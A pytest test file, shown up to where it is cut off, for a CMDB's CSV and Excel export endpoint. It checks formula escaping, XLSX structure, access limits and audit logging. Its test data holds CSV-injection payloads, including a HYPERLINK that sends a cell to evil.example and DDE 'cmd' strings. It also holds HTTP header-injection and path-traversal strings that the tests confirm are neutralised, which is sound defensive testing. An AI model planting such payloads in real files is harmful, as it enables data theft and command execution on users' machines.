"""Phase 6, step 5: export to CSV and Excel (roadmap 6.2, ADR 0054, migration 0059).

- `POST /exports/cis?format=csv|xlsx` writes the rows of a query (`cmdb.search_rows`, the statement of the search
  without paging) as a file, block by block, as the caller.
- A CSV export with code headers imports again through the CSV import with no change ("unchanged" for every row).
- The parts of an xlsx file are valid XML and make the minimal OOXML set; text that looks like a formula or holds
  control characters (also characters XML forbids) is safe; dates are date cells; strings are inline strings.
- 100,000 rows export within the time limit with flat memory; a query that finds more is refused.
- An export holds only the rows the caller may read, and is in the log of API calls.
- CSV injection (formula cells) and header injection (the file name of Content-Disposition) are safe.

Set CAIRN_EXPORT_TIMES to a file name to keep the times and the memory of the 100,000 rows exports.
"""

# ruff: noqa: E402  (runtime imports come after the guard that skips them outside the project image)

import asyncio
import csv
import io
import json
import os
import re
import time
import tracemalloc
import zipfile
from collections.abc import Awaitable, Callable, Iterator
from dataclasses import dataclass, field
from datetime import UTC, date, datetime
from pathlib import Path
from typing import Any
from urllib.parse import urlencode
from xml.etree import ElementTree

import pytest

from conftest import Postgres, in_project_image

if not in_project_image():
    for _module in ("fastapi", "psycopg", "psycopg_pool"):
        pytest.importorskip(_module)

import psycopg
from fastapi import FastAPI
from psycopg.types.json import Jsonb
from starlette.types import Message

from cairn import demo
from cairn.app import create_app
from cairn.cmdb import export
from cairn.config import Settings
from test_auth import Answer, Api, FakeIssuer, TestKey, as_dict, call, oidc, run
from test_filter_engine import ATTRIBUTES, _fresh, ok
from test_tenancy_rls import build, token

ACTOR = {"X-Actor": "ada", "X-Change-Reason": "export test"}
MAIN = "{http://schemas.openxmlformats.org/spreadsheetml/2006/main}"


def _today() -> date:
    """The day now, read when the test asks (not when the module loads: tests/test_code_rules.py)."""
    return datetime.now(UTC).date()


@pytest.fixture(scope="module")
def key() -> TestKey:
    return TestKey.make("export-key-1")


# --- An in-process call that keeps the bytes of a streamed answer ----------------------------------------------------


@dataclass
class File:
    status: int
    headers: dict[str, str]
    data: bytes = b""
    size: int = 0
    chunks: int = 0
    crlf: int = 0

    def text(self) -> str:
        return self.data.decode("utf-8")

    def json(self) -> dict[str, object]:
        return as_dict(json.loads(self.data))


async def fetch(
    app: FastAPI,
    query: dict[str, object],
    *,
    token: str | None = None,
    keep: bool = True,
    **options: object,
) -> File:
    """POST /exports/cis as a client that reads the answer chunk by chunk. Without `keep`, the chunks are counted and
    dropped, so the memory of the test is the memory of the server."""
    raw = json.dumps({"query": query}).encode()
    head = [(b"content-type", b"application/json"), (b"content-length", str(len(raw)).encode())]
    if token is not None:
        head.append((b"authorization", f"Bearer {token}".encode()))
    text = urlencode({k: str(v).lower() if isinstance(v, bool) else str(v) for k, v in options.items()})
    scope = {
        "type": "http",
        "asgi": {"version": "3.0", "spec_version": "2.4"},
        "http_version": "1.1",
        "method": "POST",
        "path": "/exports/cis",
        "raw_path": b"/exports/cis",
        "root_path": "",
        "scheme": "http",
        "query_string": text.encode(),
        "headers": head,
        "client": ("127.0.0.1", 1),
        "server": ("testserver", 80),
        "app": app,
    }
    out = File(0, {})
    parts: list[bytes] = []
    sent = False
    never = asyncio.Event()

    async def receive() -> Message:
        nonlocal sent
        if sent:
            await never.wait()
            return {"type": "http.disconnect"}
        sent = True
        return {"type": "http.request", "body": raw, "more_body": False}

    async def send(message: Message) -> None:
        if message["type"] == "http.response.start":
            out.status = int(message["status"])
            out.headers = {k.decode("latin-1").lower(): v.decode("latin-1") for k, v in message["headers"]}
        elif message["type"] == "http.response.body":
            chunk = message.get("body", b"")
            out.size += len(chunk)
            out.chunks += 1 if chunk else 0
            out.crlf += chunk.count(b"\r\n")
            if keep:
                parts.append(chunk)

    await app(scope, receive, send)
    out.data = b"".join(parts)
    return out


@dataclass
class Running:
    app: FastAPI
    api: Api
    times: list[str] = field(default_factory=list)


def serve[T](settings: Settings, scenario: Callable[[Running], Awaitable[T]], issuer: FakeIssuer | None = None) -> T:
    app = create_app(settings, http_get=(issuer or FakeIssuer([])).get)

    async def go() -> T:
        async with app.router.lifespan_context(app):

            async def api(method: str, path: str, **kwargs: Any) -> Answer:
                return await call(app, method, path, **kwargs)

            return await scenario(Running(app, api))

    return asyncio.run(go())


def rows_of(file: File, delimiter: str = ",") -> list[list[str]]:
    text = file.text()
    assert text.startswith("﻿"), "a CSV export starts with a byte order mark"
    return list(csv.reader(io.StringIO(text[1:], newline=""), delimiter=delimiter))


def xlsx_parts(file: File) -> dict[str, ElementTree.Element]:
    """Every part of the file, parsed as XML (an error here is an invalid part)."""
    with zipfile.ZipFile(io.BytesIO(file.data)) as book:
        assert book.testzip() is None
        # The file is our own output, made by the test: no untrusted XML.
        return {name: ElementTree.fromstring(book.read(name)) for name in book.namelist()}  # noqa: S314


def sheet_cells(parts: dict[str, ElementTree.Element]) -> list[dict[str, ElementTree.Element]]:
    """The cells of each row of the sheet, by column letters."""
    sheet = parts["xl/worksheets/sheet1.xml"]
    data = sheet.find(f"{MAIN}sheetData")
    assert data is not None
    out = []
    for n, row in enumerate(data.findall(f"{MAIN}row"), start=1):
        assert row.get("r") == str(n)
        cells = {}
        for c in row.findall(f"{MAIN}c"):
            ref = str(c.get("r"))
            assert ref.endswith(str(n))
            cells[ref[: -len(str(n))]] = c
        out.append(cells)
    return out


def inline_text(c: ElementTree.Element) -> str:
    assert c.get("t") == "inlineStr", ElementTree.tostring(c)
    t = c.find(f"{MAIN}is/{MAIN}t")
    assert t is not None
    return t.text or ""


# --- An estate with a value of every data type, hostile texts, contacts and links -------------------------------------

HOSTILE = {
    "formula": '=HYPERLINK("http://evil.example/?x="&A1,"click")',
    "dde": "-2+3+cmd|' /C calc'!A0",
    "at": "@SUM(1+1)*cmd|' /C calc'!A0",
    "plus": "+1+cmd|' /C calc'!A0",
    "tab": "\t=1+1",
    "markup": "<b>&amp; \"quotes\" 'single'</b>",
    "control": "a\x01b\x0bc\x1fd\x7fe",
    "not_xml": "x￾y￿z",
    "excel_escape": "_x0041_ stays",
    "lines": "line 1\r\nline 2\nline 3",
    "spaces": "  padded  ",
    "phone": "+33 1 23 45 67 89",
    "negative": "-12.5",
}


@dataclass
class Estate:
    url: str
    root: str
    child: str
    a: str
    b: str
    team: str


def _estate(url: str) -> Estate:
    async def scenario(api: Api) -> Estate:
        async def post(path: str, body: dict[str, object]) -> dict[str, object]:
            return ok(await api("POST", path, body=body, headers=ACTOR), 201)

        root = str((await post("/organizations", {"name": "Export Root"}))["id"])
        child = str((await post("/organizations", {"name": "Export Child", "parent_id": root}))["id"])
        for attr in ATTRIBUTES:
            await post("/metamodel/classes/server/attributes", {"label": f"Label {attr['code']}", **attr})
        maker = str((await post("/manufacturers", {"name": "Export Maker"}))["id"])
        box = {
            "manufacturer_id": maker,
            "name": "Box",
            "version": "2",
            "kind": "hardware",
            "end_of_support": "2030-06-30",
        }
        model = str((await post("/product-models", box))["id"])
        team = str((await post("/teams", {"name": "Export Team", "organization_id": root}))["id"])
        a = str(
            (
                await post(
                    "/cis",
                    {
                        "class": "server", "name": "ex-a", "organization_id": child, "lifecycle": "active",
                        "criticality": "high", "product_model_id": model,
                        "identifiers": [{"kind": "serial_number", "value": "SN-1"},
                                        {"kind": "serial_number", "value": "SN-0"}],
                        "attrs": {
                            "t_str": HOSTILE["formula"], "t_text": HOSTILE["lines"], "t_int": -10, "t_dec": 2.5,
                            "t_bool": True, "t_date": "2026-01-15", "t_ts": "2026-01-15T10:30:00+02:00",
                            "t_enum": "red", "t_ip": "10.1.2.3", "t_cidr": "10.1.0.0/16",
                            "t_mac": "00:11:22:33:44:55", "t_json": {"k": [1, "x"]}, "t_url": "https://a.example/x",
                            "t_email": "a@example.org", "t_phone": HOSTILE["phone"], "t_dur": "PT4H",
                            "t_md": HOSTILE["markup"], "t_lookup": "https",
                        },
                    },
                )
            )["id"]
        )  # fmt: skip
        b = str(
            (
                await post(
                    "/cis",
                    {"class": "server", "name": "ex-b", "organization_id": root, "attrs": {
                        "t_str": HOSTILE["control"] + HOSTILE["not_xml"], "t_text": HOSTILE["excel_escape"],
                        "t_md": HOSTILE["dde"], "t_url": "https://b.example", "t_dec": 1234567.125}},
                )
            )["id"]
        )  # fmt: skip
        for n, (name, text) in enumerate(HOSTILE.items()):
            await post("/cis", {"class": "server", "name": f"ex-h{n:02d}-{name}", "organization_id": root,
                                "attrs": {"t_str": text}})  # fmt: skip
        await post(f"/cis/{a}/contacts", {"party_id": team, "role": "owner"})
        await post("/relationships", {"rel_type": "connected_to", "source_id": a, "target_id": b})
        vm = str((await post("/cis", {"class": "virtual_machine", "name": "ex-vm", "organization_id": root}))["id"])
        await post("/relationships", {"rel_type": "runs_on", "source_id": vm, "target_id": b})
        return Estate(url, root, child, a, b, team)

    return run(Settings(database_url=url), scenario)


@pytest.fixture(scope="module")
def estate(postgres: Postgres) -> Iterator[Estate]:
    url = _fresh(postgres, "export")
    yield _estate(url)


ALL_COLUMNS = ["name", "class", "lifecycle", "organization", "criticality", "product_model", "end_of_support",
               "created_at", "identifier:serial_number", "contact:owner", "rel:connected_to:out",
               *[f"attr:{a['code']}" for a in ATTRIBUTES]]  # fmt: skip


# --- The rows of the database ----------------------------------------------------------------------------------------


def test_search_rows_gives_a_header_then_one_list_of_texts_per_item_and_runs_as_the_caller(estate: Estate) -> None:
    query = {"class": "server", "where": {"field": "name", "op": "starts_with", "value": "ex-"},
             "columns": ALL_COLUMNS, "sort": [{"field": "name"}]}  # fmt: skip
    with psycopg.connect(estate.url) as conn:
        rows = [r[0] for r in conn.execute(b"select r from cmdb.search_rows(%s, 100) r", (Jsonb(query),))]
        head = as_dict(rows[0])
        columns = [as_dict(c) for c in head["columns"]]  # type: ignore[attr-defined]
        assert [c["field"] for c in columns] == ALL_COLUMNS
        by = {c["field"]: c for c in columns}
        assert by["attr:t_int"]["kind"] == "number" and by["attr:t_date"]["kind"] == "date"
        assert by["created_at"]["kind"] == "timestamp" and by["attr:t_bool"]["kind"] == "bool"
        assert by["attr:t_str"]["label"] == "Label t_str" and by["contact:owner"]["label"] == "Owner"
        assert by["identifier:serial_number"]["label"] == "Serial number" and by["product_model"]["label"]
        assert by["rel:connected_to:out"]["label"] == "is connected to"
        items = rows[1:]
        assert [r[0] for r in items] == sorted(r[0] for r in items)  # the sort of the query
        a = dict(zip(ALL_COLUMNS, items[0], strict=True))
        assert a["name"] == "ex-a" and a["class"] == "server" and a["lifecycle"] == "active"
        assert a["organization"] == "Export Root/Export Child", "a path, as the CSV import reads it"
        assert a["product_model"] == "Export Maker/Box/2" and a["end_of_support"] == "2030-06-30"
        assert a["identifier:serial_number"] == "SN-0; SN-1" and a["contact:owner"] == "Export Team"
        assert a["rel:connected_to:out"] == "ex-b"
        assert str(a["created_at"]).endswith("Z") and str(a["created_at"]).startswith(str(_today().year))
        assert a["attr:t_int"] == "-10" and a["attr:t_dec"] == "2.5" and a["attr:t_bool"] == "true"
        assert json.loads(str(a["attr:t_json"])) == {"k": [1, "x"]}
        assert a["attr:t_ts"] == "2026-01-15T10:30:00+02:00", "an attribute is written as stored"
        assert all(v is None or isinstance(v, str) for r in items for v in r)
        # More rows than the limit: refused before any row, with a plain message.
        with pytest.raises(psycopg.Error) as caught:
            conn.execute(b"select r from cmdb.search_rows(%s, 2) r", (Jsonb(query),)).fetchall()
        assert caught.value.sqlstate == "CMD01" and "more than 2 items" in str(caught.value)
        conn.rollback()
        for bad in (0, 100_001, None):
            with pytest.raises(psycopg.Error) as caught, conn.transaction():
                conn.execute(b"select r from cmdb.search_rows(%s, %s) r", (Jsonb(query), bad)).fetchall()
            assert caught.value.sqlstate == "CMD01"
        # The function is STABLE and runs as the caller; the statement holds nothing of the query but codes.
        found = conn.execute(
            b"select p.prosecdef, p.provolatile from pg_proc p "
            b"where p.oid = 'cmdb.search_rows(jsonb, int)'::regprocedure"
        ).fetchone()
        assert found == (False, "s")
        text = conn.execute(b"select cmdb.filter_sql(%s, 'rows')", (Jsonb(query),)).fetchone()
        assert text is not None and "ex-" not in text[0] and "$1" in text[0]


def test_columns_of_contacts_and_links_show_in_a_page_and_wrong_columns_are_refused(estate: Estate) -> None:
    async def scenario(api: Api) -> None:
        query = {
            "class": "server",
            "where": {"field": "name", "op": "eq", "value": "ex-b"},
            "columns": ["name", "contact:owner", "rel:runs_on:in", "rel:runs_on:out", "rel:connected_to:in"],
        }
        page = ok(await api("POST", "/search/cis", body={"query": query}))
        cells = as_dict(as_dict(page["items"][0])["cells"])  # type: ignore[index]
        # A symmetric type gives both ends, whatever the direction.
        assert cells == {
            "name": "ex-b",
            "contact:owner": None,
            "rel:runs_on:in": "ex-vm",
            "rel:runs_on:out": None,
            "rel:connected_to:in": "ex-a",
        }
        for column, words in (
            ("contact:nobody", "there is no contact role nobody"),
            ("rel:nope:out", "there is no relationship type nope"),
            ("rel:depends_on:up", None),
            ("rel:depends_on", "rel:<type>:out"),
        ):
            reply = await api("POST", "/search/cis", body={"query": {"columns": ["name", column]}})
            assert reply.status == 422, (column, reply.body)
            if words:
                assert words in json.dumps(reply.body), (column, reply.body)
        # Columns only: not a filter field nor a sort key.
        for query in ({"where": {"field": "contact:owner", "op": "is_set"}}, {"sort": [{"field": "contact:owner"}]}):
            assert (await api("POST", "/search/cis", body={"query": query})).status == 422

    run(Settings(database_url=estate.url), scenario)


# --- CSV -------------------------------------------------------------------------------------------------------------


def test_csv_export_headers_formula_protection_and_options(estate: Estate) -> None:
    query = {"class": "server", "where": {"field": "name", "op": "starts_with", "value": "ex-"},
             "columns": ["name", "organization", "os_model", "attr:t_str", "attr:t_dec", "identifier:serial_number"],
             "sort": [{"field": "name"}]}  # fmt: skip

    async def scenario(r: Running) -> None:
        plain = await fetch(r.app, query)
        assert plain.status == 200, plain.data
        assert plain.headers["content-type"] == "text/csv; charset=utf-8"
        assert plain.headers["content-disposition"] == f'attachment; filename="cairn-server-{_today().isoformat()}.csv"'
        assert plain.headers["cache-control"] == "no-store" and "content-length" not in plain.headers
        assert b"\r\n" in plain.data and plain.data.count(b"\n") == plain.data.count(b"\r\n") + 1, (
            "CRLF; a bare LF in a cell"
        )
        rows = rows_of(plain)
        assert rows[0] == ["name", "organization", "os", "t_str", "t_dec", "identifier:serial_number"]
        by_name = {row[0]: row for row in rows[1:]}
        assert by_name["ex-a"][1] == "Export Root/Export Child" and by_name["ex-a"][5] == "SN-0; SN-1"
        assert by_name["ex-b"][4] == "1234567.125"
        # Formula protection: cells that a spreadsheet would run get a leading ', numbers and phones do not.
        cells = {name.split("-", 2)[2]: row[3] for name, row in by_name.items() if name.startswith("ex-h")}
        for name in ("formula", "dde", "at", "plus", "tab"):
            assert cells[name] == "'" + HOSTILE[name], name
        for name in ("markup", "control", "excel_escape", "lines", "spaces", "phone", "negative"):
            assert cells[name] == HOSTILE[name], name
        assert by_name["ex-a"][3] == "'" + HOSTILE["formula"]
        assert not any(cell.startswith(("=", "@", "\t", "\r")) for row in rows for cell in row)
        assert all(export.protect(cell) == cell for row in rows for cell in row if cell.startswith(("+", "-")))
        # raw=true: the values as they are, for scripts.
        raw = {row[0]: row for row in rows_of(await fetch(r.app, query, raw=True))[1:]}
        assert all(raw[f"ex-h{n:02d}-{k}"][3] == v for n, (k, v) in enumerate(HOSTILE.items()))
        # Semicolon: a decimal comma; labels: the labels people read.
        semi = rows_of(await fetch(r.app, query, separator="semicolon", headers="labels"), ";")
        assert semi[0] == ["Name", "Organization", "Operating system", "Label t_str", "Label t_dec", "Serial number"]
        assert {row[0]: row for row in semi[1:]}["ex-b"][4] == "1234567,125"
        # Default columns, no class: the file name says `items`.
        everything = await fetch(r.app, {})
        assert everything.status == 200
        assert f'filename="cairn-items-{_today().isoformat()}.csv"' in everything.headers["content-disposition"]
        assert rows_of(everything)[0] == ["name", "class", "lifecycle", "organization", "criticality", "eol_status"]

    serve(Settings(database_url=estate.url), scenario)


def test_header_injection_through_the_file_name_is_safe(estate: Estate) -> None:
    for hostile in ("server\r\nSet-Cookie: a=b", 'x"; filename="evil.exe', "../../etc/passwd", "Serveur é", "a" * 99):
        name = export.file_name(hostile, "csv", date(2026, 12, 11))
        assert name == "cairn-items-2026-12-11.csv", hostile
    assert export.file_name("application_instance", "xlsx", date(2026, 1, 2)) == (
        "cairn-application_instance-2026-01-02.xlsx"
    )

    async def scenario(r: Running) -> None:
        for cls in ("server\r\nSet-Cookie: a=b", 'server"; filename="x.exe', "SERVER", "server\x00"):
            reply = await fetch(r.app, {"class": cls})
            assert reply.status == 422, (cls, reply.status)
            assert "set-cookie" not in reply.headers and "content-disposition" not in reply.headers
        # Options are a closed list: anything else is refused before the export runs.
        for options in ({"format": "pdf"}, {"separator": "tab"}, {"headers": "x\r\ny: z"}, {"raw": "maybe"}):
            assert (await fetch(r.app, {}, **options)).status == 422, options

    serve(Settings(database_url=estate.url), scenario)


def test_formula_protection_rules() -> None:
    for text in ("=1+1", "+cmd", "-cmd|x", "@SUM(A1)", "\t=1", "\r=1", "-1+2-cmd", "+ 1 2 3 x"):
        assert export.protect(text) == "'" + text, text
    for text in ("-5", "+33 1 23 45 67 89", "-12.5", "+1,5", "a=b", " =1", "'=1", "", "plain"):
        assert export.protect(text) == text, text


# --- CSV round trip --------------------------------------------------------------------------------------------------


def test_a_csv_export_with_code_headers_imports_again_with_no_change(postgres: Postgres) -> None:
    """The demo estate, class by class, with every column the import knows (the 30 columns of a query at most)."""
    url = _fresh(postgres, "export_round")
    assert demo.load(url) > 0
    with psycopg.connect(url) as conn:
        classes = [
            str(r[0])
            for r in conn.execute(
                b"select distinct k.code from cmdb.ci c join cmdb.ci_class k on k.id = c.class_id "
                b"where c.deleted_at is null order by 1"
            )
        ]
    assert len(classes) >= 5

    async def scenario(r: Running) -> None:
        total = 0
        for cls in classes:
            fields = [as_dict(f) for f in (await r.api("GET", f"/classes/{cls}/filter-fields")).body]  # type: ignore[union-attr]
            extra = [str(f["field"]) for f in fields if str(f["field"]).startswith(("attr:", "identifier:"))]
            columns = ["class", "name", "lifecycle", "organization", "criticality", "product_model", "os_model"]
            columns += extra[: 30 - len(columns)]
            query = {"class": cls, "columns": columns, "include_obsolete": True}
            for options in ({}, {"separator": "semicolon"}):
                file = await fetch(r.app, query, **options)
                assert file.status == 200, (cls, file.data)
                reply = await r.api("POST", "/imports/cis", body=file.text(), headers=ACTOR)
                result = ok(reply)
                rows = [as_dict(x) for x in result["rows"]]  # type: ignore[attr-defined]
                changed = [x for x in rows if x["action"] != "unchanged"]
                assert not changed, (cls, options, changed[:3], file.text()[:2000])
                assert result["unchanged"] == len(rows) and result["applied"] is False
                total += len(rows)
        assert total >= 30

    serve(Settings(database_url=url), scenario)


def test_the_hostile_estate_imports_again_unchanged_with_raw(estate: Estate) -> None:
    """With `raw`, every value comes back as stored (formula-like texts too); the default file changes only them."""
    columns = ["class", "name", "organization", "criticality", "product_model", "identifier:serial_number"]
    columns += [f"attr:{a['code']}" for a in ATTRIBUTES if a["code"] not in ("t_ref",)]
    query = {"class": "server", "where": {"field": "name", "op": "starts_with", "value": "ex-"}, "columns": columns}

    async def scenario(r: Running) -> None:
        raw = await fetch(r.app, query, raw=True)
        result = ok(await r.api("POST", "/imports/cis", body=raw.text(), headers=ACTOR))
        rows = [as_dict(x) for x in result["rows"]]  # type: ignore[attr-defined]
        # ex-a holds two serial numbers: the cell `SN-0; SN-1` is one new value for the import (ADR 0054). The import
        # trims a value of a string attribute (only text and markdown keep their spaces): `  padded  ` changes.
        changed = {str(x["item"]) for x in rows if x["action"] != "unchanged"}
        assert changed == {"server ex-a", "server ex-h10-spaces"}, [x for x in rows if x["action"] != "unchanged"]
        protected = ok(await r.api("POST", "/imports/cis", body=(await fetch(r.app, query)).text(), headers=ACTOR))
        updated = {str(as_dict(x)["item"]) for x in protected["rows"] if as_dict(x)["action"] == "update"}  # type: ignore[attr-defined]
        assert {"server ex-h00-formula", "server ex-h01-dde", "server ex-h02-at"} <= updated
        assert "server ex-h11-phone" not in updated and "server ex-h12-negative" not in updated

    serve(Settings(database_url=estate.url), scenario)


# --- Excel -----------------------------------------------------------------------------------------------------------


def test_the_xlsx_parts_are_valid_xml_of_the_minimal_set_and_hostile_text_is_safe(estate: Estate) -> None:
    query = {"class": "server", "where": {"field": "name", "op": "starts_with", "value": "ex-"},
             "columns": ALL_COLUMNS, "sort": [{"field": "name"}]}  # fmt: skip

    async def scenario(r: Running) -> None:
        file = await fetch(r.app, query, format="xlsx", headers="labels")
        assert file.status == 200, file.data
        assert file.headers["content-type"] == export.XLSX_TYPE
        assert file.headers["content-disposition"] == f'attachment; filename="cairn-server-{_today().isoformat()}.xlsx"'
        parts = xlsx_parts(file)
        assert set(parts) == {"[Content_Types].xml", "_rels/.rels", "xl/workbook.xml", "xl/_rels/workbook.xml.rels",
                              "xl/styles.xml", "xl/worksheets/sheet1.xml"}  # fmt: skip
        ct = "{http://schemas.openxmlformats.org/package/2006/content-types}"
        overrides = {
            o.get("PartName"): o.get("ContentType") for o in parts["[Content_Types].xml"].iter(f"{ct}Override")
        }
        assert overrides["/xl/workbook.xml"].endswith("sheet.main+xml")  # type: ignore[union-attr]
        assert overrides["/xl/worksheets/sheet1.xml"].endswith("worksheet+xml")  # type: ignore[union-attr]
        assert overrides["/xl/styles.xml"].endswith("styles+xml")  # type: ignore[union-attr]
        rel = "{http://schemas.openxmlformats.org/package/2006/relationships}"
        assert [x.get("Target") for x in parts["_rels/.rels"].iter(f"{rel}Relationship")] == ["xl/workbook.xml"]
        targets = {x.get("Target") for x in parts["xl/_rels/workbook.xml.rels"].iter(f"{rel}Relationship")}
        assert targets == {"worksheets/sheet1.xml", "styles.xml"}
        sheets = list(parts["xl/workbook.xml"].iter(f"{MAIN}sheet"))
        assert [s.get("name") for s in sheets] == ["Items"]
        # No shared strings: every text is an inline string; no cell is a formula.
        sheet = parts["xl/worksheets/sheet1.xml"]
        assert not list(sheet.iter(f"{MAIN}f"))
        assert sheet.find(f"{MAIN}sheetViews/{MAIN}sheetView/{MAIN}pane").get("state") == "frozen"  # type: ignore[union-attr]
        rows = sheet_cells(parts)
        letters = [export.column_letters(n) for n in range(len(ALL_COLUMNS))]
        col = dict(zip(ALL_COLUMNS, letters, strict=True))
        assert sheet.find(f"{MAIN}autoFilter").get("ref") == f"A1:{letters[-1]}{len(rows)}"  # type: ignore[union-attr]
        head = rows[0]
        assert all(c.get("s") == "1" for c in head.values()), "a bold header"
        assert inline_text(head[col["created_at"]]) == "Created (UTC)"
        assert inline_text(head[col["attr:t_str"]]) == "Label t_str"
        items = {inline_text(r["A"]): r for r in rows[1:]}
        a = items["ex-a"]
        # Numbers, true/false, dates and date-times are typed cells.
        assert a[col["attr:t_int"]].get("t") is None and a[col["attr:t_int"]].findtext(f"{MAIN}v") == "-10"
        assert a[col["attr:t_dec"]].findtext(f"{MAIN}v") == "2.5"
        assert a[col["attr:t_bool"]].get("t") == "b" and a[col["attr:t_bool"]].findtext(f"{MAIN}v") == "1"
        day = a[col["attr:t_date"]]
        assert day.get("s") == "2" and day.findtext(f"{MAIN}v") == str((date(2026, 1, 15) - date(1899, 12, 30)).days)
        eos = a[col["end_of_support"]]
        assert eos.get("s") == "2" and eos.findtext(f"{MAIN}v") == str((date(2030, 6, 30) - date(1899, 12, 30)).days)
        moment = a[col["attr:t_ts"]]
        serial = float(moment.findtext(f"{MAIN}v") or "0")
        assert moment.get("s") == "3" and abs(serial - (46037 + 8.5 / 24)) < 1e-6, "10:30 at +02:00 is 08:30 UTC"
        assert a[col["created_at"]].get("s") == "3"
        assert inline_text(a[col["attr:t_ip"]]) == "10.1.2.3"
        assert inline_text(a[col["organization"]]) == "Export Root/Export Child"
        # Texts: a formula stays a text, markup is escaped, control characters and characters XML forbids are gone,
        # line breaks and `_x0041_` stay as written.
        assert inline_text(a[col["attr:t_str"]]) == HOSTILE["formula"]
        assert inline_text(a[col["attr:t_md"]]) == HOSTILE["markup"]
        assert inline_text(a[col["attr:t_text"]]) == HOSTILE["lines"]
        b = items["ex-b"]
        assert inline_text(b[col["attr:t_str"]]) == "abcd\x7fexyz", "DEL is allowed in XML 1.0"
        assert inline_text(b[col["attr:t_text"]]) == HOSTILE["excel_escape"].replace("_x0041_", "_x005F_x0041_")
        assert b[col["attr:t_dec"]].findtext(f"{MAIN}v") == "1234567.125"
        assert col["attr:t_int"] not in b, "an empty value is no cell"
        for n, (name, text) in enumerate(HOSTILE.items()):
            got = inline_text(items[f"ex-h{n:02d}-{name}"][col["attr:t_str"]])
            if name == "control":
                assert got == "abcd\x7fe"
            elif name == "not_xml":
                assert got == "xyz"
            elif name == "excel_escape":
                assert got == "_x005F_x0041_ stays"
            else:
                assert got == text, name
        # The raw bytes hold no character XML forbids and no unescaped markup of the data.
        sheet_xml = zipfile.ZipFile(io.BytesIO(file.data)).read("xl/worksheets/sheet1.xml").decode()
        assert "\x01" not in sheet_xml and "￾" not in sheet_xml and "<b>" not in sheet_xml
        assert "&lt;b&gt;&amp;amp;" in sheet_xml and "&#13;" in sheet_xml

    serve(Settings(database_url=estate.url), scenario)


def test_xlsx_writer_cuts_long_cells_and_keeps_dates_it_cannot_store_as_text() -> None:
    long = "é" * (export.MAX_CELL + 10)
    assert len(export.xml_text(long)) == export.MAX_CELL
    assert export.xml_text("a\x00b\x08c\ud800d\U0001f600") == "abcd\U0001f600"
    columns = [export.ExportColumn(field="d", label="D", kind="date"), export.ExportColumn(field="n", label="N",
               kind="number"), export.ExportColumn(field="t", label="T", kind="timestamp")]  # fmt: skip

    async def blocks() -> export.Rows:
        yield [["1899-01-01", "1e400", "not a time"], ["2026-02-30", "12345678901234567890", "2026-01-01T00:00:00"]]

    async def collect() -> bytes:
        return b"".join([c async for c in export.xlsx_file(columns, blocks(), labels=False)])

    file = File(200, {}, asyncio.run(collect()))
    rows = sheet_cells(xlsx_parts(file))
    assert [inline_text(rows[1][x]) for x in "ABC"] == ["1899-01-01", "1e400", "not a time"]
    assert inline_text(rows[2]["A"]) == "2026-02-30" and inline_text(rows[2]["B"]) == "12345678901234567890"
    assert rows[2]["C"].findtext(f"{MAIN}v") == repr(float((date(2026, 1, 1) - date(1899, 12, 30)).days))
    assert export.column_letters(0) == "A" and export.column_letters(25) == "Z" and export.column_letters(26) == "AA"
    assert (
        export.column_letters(29) == "AD" and export.column_letters(701) == "ZZ" and export.column_letters(702) == "AAA"
    )


# --- Tenancy, the log of API calls, rights and the number of exports at once ----------------------------------------


def test_an_export_holds_only_what_the_caller_reads_and_is_in_the_log(postgres: Postgres, key: TestKey) -> None:
    url = _fresh(postgres, "export_rls")
    e = build(url)
    alma = token(key, "alma", "product-owner")
    reader = token(key, "rita", "risk-manager")
    nobody = token(key, "nobody", "offline_access")
    queries: list[dict[str, object]] = [
        {"columns": ["name", "organization", "class", "contact:owner", "rel:runs_on:in", "rel:depends_on:out",
                     "rel:contains:out", "rel:runs_on:out"], "include_obsolete": True},
        {"where": {"field": "name", "op": "contains", "value": "zeta"}},
        {"where": {"field": "organization", "op": "eq", "value": e.group, "subtree": True}, "columns": ["name", "id"]},
        {"text": "zeta"},
    ]  # fmt: skip

    async def scenario(r: Running) -> None:
        listed = ok(await r.api("GET", "/cis?limit=200&include_obsolete=true", token=alma))
        visible = {str(as_dict(i)["name"]) for i in listed["items"]}  # type: ignore[attr-defined]
        for query in queries:
            for options in ({}, {"format": "xlsx"}):
                file = await fetch(r.app, query, token=alma, **options)
                assert file.status == 200, (query, file.data)
                if options:
                    sheet = zipfile.ZipFile(io.BytesIO(file.data)).read("xl/worksheets/sheet1.xml")
                    text = sheet.decode().lower()
                else:
                    text = file.text().lower()
                for canary in e.canaries():
                    assert canary.lower() not in text, (query, options, canary)
        everything = rows_of(await fetch(r.app, queries[0], token=alma))
        assert {row[0] for row in everything[1:]} == visible
        # The links of a shared server to items of unit B are not named; its own link to unit A is.
        esx = {row[0]: row for row in everything[1:]}["it-esx"]
        assert esx[4] == "alpha-inst"
        # A reader exports too; a token with no role is refused; the administrator sees unit B.
        assert (await fetch(r.app, {}, token=reader)).status == 200
        assert (await fetch(r.app, {}, token=nobody)).status == 403
        admin = rows_of(await fetch(r.app, queries[1], token=token(key, "root", "admin")))
        assert {row[0] for row in admin[1:]} >= {"zeta-inst", "zeta-app"}
        # Two exports at once per process: a third is answered 429.
        r.app.state.export_slots = export.ExportSlots(0)
        busy = await fetch(r.app, {}, token=alma)
        assert busy.status == 429 and busy.headers.get("retry-after") == "10"
        r.app.state.export_slots = export.ExportSlots(2)
        # A slot is given back after an export, after a refused one and after a reader that goes away.
        assert (await fetch(r.app, {"class": "nope"}, token=alma)).status == 422
        assert (await fetch(r.app, {}, token=alma)).status == 200
        assert r.app.state.export_slots.free == 2

    serve(oidc(url), scenario, FakeIssuer([key]))
    with psycopg.connect(url) as conn:
        calls = conn.execute(
            b"select status, actor, roles from audit.api_call where route = '/exports/cis' and method = 'POST'"
        ).fetchall()
    statuses = [c[0] for c in calls]
    assert statuses.count(200) >= 10 and 403 in statuses and 429 in statuses and 422 in statuses
    assert any(c[1] == "alma" and c[2] == ["product-owner"] for c in calls)


def test_only_the_export_post_reads_and_stays_in_the_log() -> None:
    """The mark `x-cairn-logged-read` opens a POST to every role: only the export carries it."""
    from cairn.auth.api import is_read_only, reads_only

    spec = json.loads((Path(__file__).parent.parent / "openapi.json").read_text(encoding="utf-8"))
    marked = {
        (method.upper(), path)
        for path, item in spec["paths"].items()
        for method, operation in item.items()
        if isinstance(operation, dict) and operation.get("x-cairn-logged-read") is True
    }
    assert marked == {("POST", "/exports/cis")}
    assert "x-cairn-read-only" not in spec["paths"]["/exports/cis"]["post"]

    def routes(items: list[object]) -> Iterator[object]:
        for item in items:
            inner = getattr(item, "original_router", None) or item
            if hasattr(inner, "routes"):
